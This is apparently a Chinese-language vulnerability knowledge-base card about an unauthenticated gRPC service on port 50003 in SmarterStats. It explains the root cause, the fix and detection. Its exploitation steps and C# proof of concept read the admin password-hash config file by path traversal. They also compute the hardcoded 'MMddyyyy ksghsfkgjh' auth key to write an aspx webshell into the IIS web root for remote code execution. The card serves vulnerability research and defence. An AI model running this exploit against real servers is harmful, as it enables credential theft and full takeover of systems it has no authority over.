---
id: web-dotnet-smarterstats-grpc-serviceoperations-arbitrary-file-read-write-webshell-rce
title: SmarterStats gRPC ServiceOperations 未授权任意文件读写：硬编码日期密钥伪造 Auth 后写 aspx webshell 实现 RCE
type: scenario
domain: web
path: web/dotnet
technique: smarterstats-grpc-serviceoperations-file-read-write-auth-hardcoded-key
aliases:
- SmarterStats 任意文件读写
- SmarterStats gRPC RCE
- GetExportedLogsForSite 路径穿越
- SaveFileTo 任意文件写入
- SSSvc.exe 50003
tags:
- dotnet
- smarterstats
- grpc
- unauthenticated
- arbitrary-file-read
- arbitrary-file-write
- path-traversal
- hardcoded-key
- webshell
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V818
  verified_at: '2026-11-15T14:07:54+08:00'
  notes: 已对照原文全文与19张图片核对：SSSvc.exe 监听 0.0.0.0:50003（IPv6 亦监听）、StartGrpc 注册 Query/SiteList/ServiceOperations/SiteControl 于 ServerCredentials.Insecure、GetExportedLogsForSite 用 Path.Combine(ServiceTemporaryDirectory, FileToDownload)+File.OpenRead 读 AppConfig.xml（含 PasswordHash）、SaveFileTo 用 CreationDate 的 MMddyyyy+' ksghsfkgjh' 生成/校验 Base64 Auth 后 Directory.CreateDirectory+File.WriteAllBytes 写 MRS\test.aspx，均与截图一致。原文 PoC 只写到 test.aspx 未实际访问 webshell 回连，RCE 由写入 IIS Web 根目录 aspx 推定（文章标题即 RCE），已在卡内按此表述。原文仅给测试版本 2016 build 8011、未给受影响区间，未设 affected_versions。dedup 均为 related/new，dup-scan 无本卡 pair。
---

## 一句话结论

SmarterStats（原文测试 2016 build 8011）的 `SSSvc.exe` 在 `0.0.0.0:50003` 上以 `ServerCredentials.Insecure` 暴露 gRPC 的 `ServiceOperations` 服务且无有效认证：`GetExportedLogsForSite` 把客户端传入的 `FileToDownload` 直接 `Path.Combine` 到临时目录后 `File.OpenRead`，可路径穿越读取任意文件（如 `AppConfig.xml` 中的管理员密码哈希）；`SaveFileTo` 的写文件鉴权是用硬编码密钥（`MMddyyyy + " ksghsfkgjh"`，日期取自请求里的 `CreationDate`）对文件名做 Base64 校验，攻击者可自行计算通过，随后任意路径写文件——把 aspx webshell 写进 `MRS` Web 目录即可 RCE。

## 原理

- **未授权的 gRPC 入口**：`ServiceWorker.Start()` 调用 `GrpcManager.StartGrpc()`，注册 `Query`、`SiteList`、`ServiceOperations`、`SiteControl` 四个服务，并以 `new ServerPort("0.0.0.0", 50003, ServerCredentials.Insecure)` 监听；`Insecure` 表示不启用 TLS，拦截器仅做请求日志，没有任何认证/授权校验，任何能访问 50003 的主机都可直接调用全部 RPC 方法。
- **任意文件读**：`ServiceOperationsServiceImplementation.GetExportedLogsForSite` 中 `string text = Path.Combine(Constants.ServiceTemporaryDirectory, this.request.FileToDownload)`。`Path.Combine` 不会清理 `..`，`FileToDownload` 传 `..\..\MRS\App_Data\Config\AppConfig.xml` 即可跳出临时目录，`File.OpenRead(text)` 后分块写回响应流，实现任意文件读取。
- **文件写鉴权是假防线**：`SaveFileTo` 用 `CryptographyHelper` 校验 `DecodeFromBase64(Auth).Equals(filename)`，但 `SetKey(CreationDate.ToString("MMddyyyy") + " ksghsfkgjh", null)` 的密钥 = 请求里可自报的 `CreationDate` 日期 + 固定字符串，客户端按同一算法生成 `Auth` 即可通过，等价于硬编码密钥。
- **任意文件写**：校验通过后执行 `Directory.CreateDirectory(Path.GetDirectoryName(filename)); File.WriteAllBytes(filename, request.FileData)`，路径与内容完全由请求控制（原文 PoC 写入 `C:\Program Files (x86)\SmarterTools\SmarterStats\MRS\test.aspx`）。
- **为什么能到 RCE**：`MRS` 是 IIS 下的 Web 根目录，写入 `.aspx` 后直接访问即由 ASP.NET 解析执行，形成「gRPC 未授权文件写 → webshell → 命令执行」完整链。
- **修复方式**（原文对比）：`GetExportedLogsForSite` 增加 `GrpcChangeAuth.VerifyAuthString(request.ServiceKey)` 并用 `Path.GetFileName` 截断目录；`SaveFileTo` 增加扩展名白名单与路径正则（限制在 `\WebLogs\\d+\` 等目录），并校验 `ServiceKey`。

## 触发条件

- 目标运行 SmarterStats（原文测试版本 2016 build 8011；原文未给出明确受影响版本区间），`SSSvc.exe` 默认监听 `0.0.0.0:50003`。
- 攻击者能访问 50003 端口（默认对外监听）。
- 服务进程对目标写入路径有权限（服务默认以高权限账号运行，对安装目录 MRS 可写）。
- MRS 目录为 IIS 站点目录且允许执行 aspx（默认安装即如此）。

## 利用步骤

1. 探测 `50003` 端口 gRPC 服务（`netstat -ano | findstr 50003` 确认监听，可直接连接）。
2. 引用 SmarterStats 自带的 `SmarterStats.Config.Protos`/`SmarterStats.Config.Utility` 程序集，建 `Channel("target:50003", ChannelCredentials.Insecure)`，用 `ServiceOperations.ServiceOperationsClient` 调用（服务端自带 client 类，无需手写 protobuf）。
3. 调 `GetExportedLogsForSite`，`FileToDownload` 传 `..\..\MRS\App_Data\Config\AppConfig.xml` 等相对路径，读取配置文件（可拿到管理员密码哈希、SMTP 配置等）。
4. 调 `SaveFileTo`：`Filename` 指向 `MRS\test.aspx`，`CreationDate` 设为当前时间，按 `MMddyyyy + " ksghsfkgjh"` 生成 `Auth`，`FileData` 为 aspx webshell 内容。
5. 访问 `http://target/test.aspx`，webshell 执行命令完成 RCE。

## PoC

```csharp
var channel = new Channel("target:50003", ChannelCredentials.Insecure);
var client = new ServiceOperations.ServiceOperationsClient(channel);

// 任意文件读
var readReq = new GetExportedLogsForSiteRequest { FileToDownload = @"..\..\MRS\App_Data\Config\AppConfig.xml" };
var stream = client.GetExportedLogsForSite(readReq);
while (await stream.ResponseStream.MoveNext())
    Console.WriteLine(stream.ResponseStream.Current.Data.ToStringUtf8());

// 任意文件写：按硬编码日期密钥自算 Auth
var writeReq = new SaveFileToRequest { Filename = @"C:\Program Files (x86)\SmarterTools\SmarterStats\MRS\test.aspx" };
var ts = Timestamp.FromDateTime(DateTime.UtcNow);
writeReq.CreationDate = ts;
writeReq.LastWriteDate = ts;
var crypto = new CryptographyHelper(0);
crypto.SetKey(ts.ToDateTime().ToString("MMddyyyy") + " ksghsfkgjh", null);
writeReq.Auth = crypto.EncodeToBase64(writeReq.Filename);
writeReq.FileData = ByteString.CopyFromUtf8(webshellContent);
client.SaveFileTo(writeReq);
```

## 变体与关联

- 同一 gRPC 服务还暴露 `SendFileTo`、`CheckDestinationForMove`、`DeleteSite`、`StartExportingLogs` 等方法（原文仅审计了读/写两个），在修复不完整时可能还有其他文件/站点操作面。
- 同厂商 SmarterMail 另有未授权 RCE 链，见 [[web-dotnet-smartermail-connect-to-hub-mount-command-rce]]，但入口与利用机制不同（HTTP 接口 + ConnectToHub 命令注入 vs gRPC 文件读写）。
- 通用模式：内嵌 gRPC 服务以 `ServerCredentials.Insecure` 绑定 0.0.0.0 且缺少认证拦截器时，攻击面等于把服务实现的全部 RPC 方法直接暴露给网络；服务实现若直接使用请求字段做文件/路径/命令操作即形成完整原语。
- 关联：Java 生态 gRPC 承载序列化数据的利用见 [[web-java-deserialization-grpc-bytes-field-ysoserial]]；RustFS gRPC 硬编码令牌见 [[web-generic-auth-rustfs-grpc-hardcoded-token-bypass]]，均为 gRPC 认证缺失类问题。

## 检测与防御

- 升级到修复版本：`GetExportedLogsForSite` 使用 `Path.GetFileName` 并校验 `ServiceKey`；`SaveFileTo` 限制扩展名与路径正则；或对 50003 增加 TLS 与认证拦截器。
- 网络：50003 不对公网开放，仅允许受管主机访问；防火墙限制。
- 权限：SmarterStats 服务账号不得对 Web 根目录、配置目录可写；启用文件完整性监控。
- 检测：50003 上出现非常规 gRPC 客户端 UA、调用 `GetExportedLogsForSite`/`SaveFileTo` 且参数含 `..`；MRS 目录新增 `.aspx`/`.ashx` 文件；`AppConfig.xml` 等敏感配置被读后出现异常登录或后续请求。
